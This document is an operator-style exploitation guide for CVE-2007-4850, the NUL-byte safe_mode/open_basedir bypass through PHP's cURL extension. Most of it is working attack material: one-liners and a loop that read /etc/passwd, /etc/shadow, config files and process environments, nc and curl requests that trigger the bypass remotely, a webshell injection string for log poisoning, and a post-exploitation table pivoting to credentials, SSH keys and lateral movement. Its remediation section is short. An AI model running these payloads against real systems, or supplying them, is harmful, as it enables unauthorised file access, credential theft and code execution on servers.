## PHP 5.2.4/5.2.5 cURL safe_mode / open_basedir Bypass (CVE-2007-4850)

### When to use
- Target runs PHP 5.2.4 or 5.2.5 **and** `ext/curl` is loaded.
- `safe_mode=On` or `open_basedir` blocks reads of files outside the script's directory.
- You can execute PHP on the host (LFI/RFI, upload, code injection, admin panel) or reach an endpoint that pipes user-controlled URLs into `curl_exec()`.
- Goal is **file read**, not code execution. Chain it (log/session poisoning, LFI) for execution.
- Worthless on patched5.2.x (≥5.2.6), PHP ≥5.4 (safe_mode removed), or builds with `open_basedir` enforcement fixed.

### Preconditions checklist| Requirement | How to confirm | Notes |
|---|---|---|
| PHP5.2.4 / 5.2.5 exactly | `phpinfo()` → `PHP Version` line |5.2.6+ patched; other minors unaffected |
| cURL extension enabled | `phpinfo()` → `cURL support => enabled` | Extension must be loaded, not just compiled |
| `curl_init`/`curl_exec` callable | `php -r 'var_dump(function_exists("curl_init"));'` | `disable_functions` listing matters |
| A PHP execution primitive | LFI/RFI, file upload, webshell, param injection into `curl_exec()` | The bypass is useless without code running |
| `allow_url_fopen` may be Off | Not required | ext/curl handles `file://` itself |

### Step 1 — Confirm the version and extension

```bash
curl -s 'http://TARGET/index.php?phpinfo=1' | grep -iE 'PHP Version|cURL support'
```

Local shell on the box (if you have it):

```bash
php -r 'echo PHP_VERSION, PHP_EOL; var_dump(extension_loaded("curl"));'
```

### Step 2 — Verify the guard is actually engaged

```bash
php -i | grep -iE 'safe_mode|open_basedir|allow_url_fopen'
```

`open_basedir` set (e.g. `/var/www/html:/tmp`) and a read of `/etc/passwd` fails → guard active.

Baseline failure check:

```bash
php -r 'var_dump(@file_get_contents("/etc/passwd"));'
```

Expect `false` or a `Warning: open_basedir restriction in effect`.

### Step 3 — Run the one-liner bypassRun in the target's PHP context (via webshell, LFI→`php://filter` write, or an endpoint that evaluates input):

```
var_dump(curl_exec(curl_init("file://safe_mode_bypass\x00".__FILE__)));
```

Success indicator: the script's own source is dumped to output.

### Step 4 — Explicit arbitrary file read

Replace `__FILE__` with any absolute path; the NUL-terminated prefix is the bypass token:

```
var_dump(curl_exec(curl_init("file://safe_mode_bypass\x00/etc/passwd")));
```

```
var_dump(curl_exec(curl_init("file://safe_mode_bypass\x00/var/www/html/config.php")));
```

Loop variant for directory listings / bulk collection:

```php
<?php
$targets = ['/etc/passwd','/etc/shadow','/var/www/html/index.php','/proc/self/cmdline','/proc/self/environ'];
foreach ($targets as $t) {
    echo "=== $t ===\n";
    var_dump(curl_exec(curl_init("file://safe_mode_bypass\x00" . $t)));
}
?>
```

Relative-traversal form when absolute paths are filtered but resolution is done by libcurl:

```
var_dump(curl_exec(curl_init("file://x\x00../../../../etc/passwd")));
```

### Step 5 — Trigger via a remote endpoint (no shell)

If the application mirrors user input into `curl_exec()`, send a single request with the NUL-prefixed URL:

```bash
printf 'GET /fetch.php?url=file://safe_mode_bypass\x00/etc/passwd HTTP/1.1\r\nHost: TARGET\r\nConnection: close\r\n\r\n' | nc TARGET 80
```

For HTTP-only stacks that strip NULs, send percent-encoded form and let the app decode it *before* the call:

```bash
curl -s --get 'http://TARGET/fetch.php' --data-urlencode 'url=file://safe_mode_bypass%00/etc/passwd'
```

### Critical implementation details

| Detail | Requirement | Wrong approach |
|---|---|---|
| NUL byte | Real `0x00` — use `\x00` in a double-quoted PHP string or `chr(0)` | Percent-encoding `%00` is unreliable / often truncated before PHP sees it |
| Prefix token | Any non-empty prefix works (`safe_mode_bypass`, `x`) | Empty prefix before NUL behaves like a normal `file://` path |
| Quoting | Double quotes or string concatenation with `chr(0)` | Single-quoted `'\x00'` yields the literal 6 characters, not a NUL |
| Path after NUL | Absolute path, or `../` traversal resolved by libcurl | Relying on `open_basedir`-prefixed path — the guard validates the pre-NUL string |
| Output | `var_dump`/`echo` of the returned string | Assuming binary-safe display; base64-encode if the body is binary |

NUL-safe string construction without escape-sequence ambiguity:

```php
$payload = "file://safe_mode_bypass" . chr(0) . "/etc/passwd";
var_dump(curl_exec(curl_init($payload)));
```

### Why it works (operator mental model)
- PHP 5.2.4/5.2.5 validated `file://` paths for `safe_mode`/`open_basedir` by parsing the URL and checking one component.
- The NUL byte truncated the string differently for the validator than for libcurl: the guard approved the path after the NUL, while libcurl used the pre-NUL portion as the URL container and the post-NUL portion as the file to open.
- Result: the check passes and the file placed after the NUL is returned to the caller.
- Any check performed before the NUL byte, or one that skips realpath-style resolution, is vulnerable to the same truncation class.

### Post-exploitation chain (file read → execution)

| Target file | Pivot to |
|---|---|
| `/var/log/apache2/access.log`, `/var/log/nginx/access.log` | LFI → `php://filter` on the log for webshell delivery |
| `/var/lib/php/sessions/sess_*` | Session file inclusion → code execution |
| `/var/www/html/config.php`, `.env` | Credentials, DB strings, API keys, JWT secrets |
| `/etc/passwd` | Usernames, home dirs, shell → credential attacks |
| `/root/.ssh/id_rsa`, `/root/.bash_history` | Lateral movement |

Injection string for log poisoning (append to a User-Agent or parameter):

```
<?php echo shell_exec($_GET['c']); ?>
```

### Failure triage

| Symptom | Likely cause | Action |
|---|---|---|
| `curl_init(): supplied argument is not a valid URL` | NUL not real; `\x00` in single quotes | Use double quotes or `chr(0)` |
| `file_get_contents` guard error but curl also fails | `curl_*` in `disable_functions` | Check `php -i | grep disable_functions`; pick another primitive |
| Returns empty string | Path wrong, or file unreadable by the web user | Confirm path with `curl_exec` on `__FILE__` first |
| Works for `__FILE__` only | Path after NUL must be absolute or `../`-prefixed | Switch to `file://x\x00../../../../etc/passwd` |
| Warning about `open_basedir` still emitted | Guard ran on a different URL form | Try `file://` with `localhost`/relative traversal variants |

### Related historical cURL bypasses (same truncation class)

| ID | Affected | Note |
|---|---|---|
| CVE-2007-4850 | PHP 5.2.4 / 5.2.5 + ext/curl | This technique |
| CVE-2006-2563 | PHP 4.4.2 / 5.1.4 | libcurl wrapper allowed `file://` with embedded NUL to bypass `open_basedir`; fixed before 5.2.x |
| PHP bug #30609 | Early PHP 5.x | `file://` used without canonicalization |
| PHP bug #36223 | PHP 5.x | cURL bypassing `open_basedir`; pre-NUL checks remain prone to truncation |

### Remediation (for reporting)

- Upgrade PHP to a supported release (≥5.4 removes `safe_mode`; ≥5.6/7.x modernizes `open_basedir` enforcement).
- Backport the distro `ext/curl` parsing fix to any frozen 5.2.x host.
- Where legacy PHP must stay: keep `open_basedir` minimal, deny `file://` at the application layer, and ensure `disable_functions` covers `curl_init`/`curl_exec` if unused.
- Validate every URL user input against an allowlist of schemes (`http`, `https`) before it reaches `curl_setopt`.
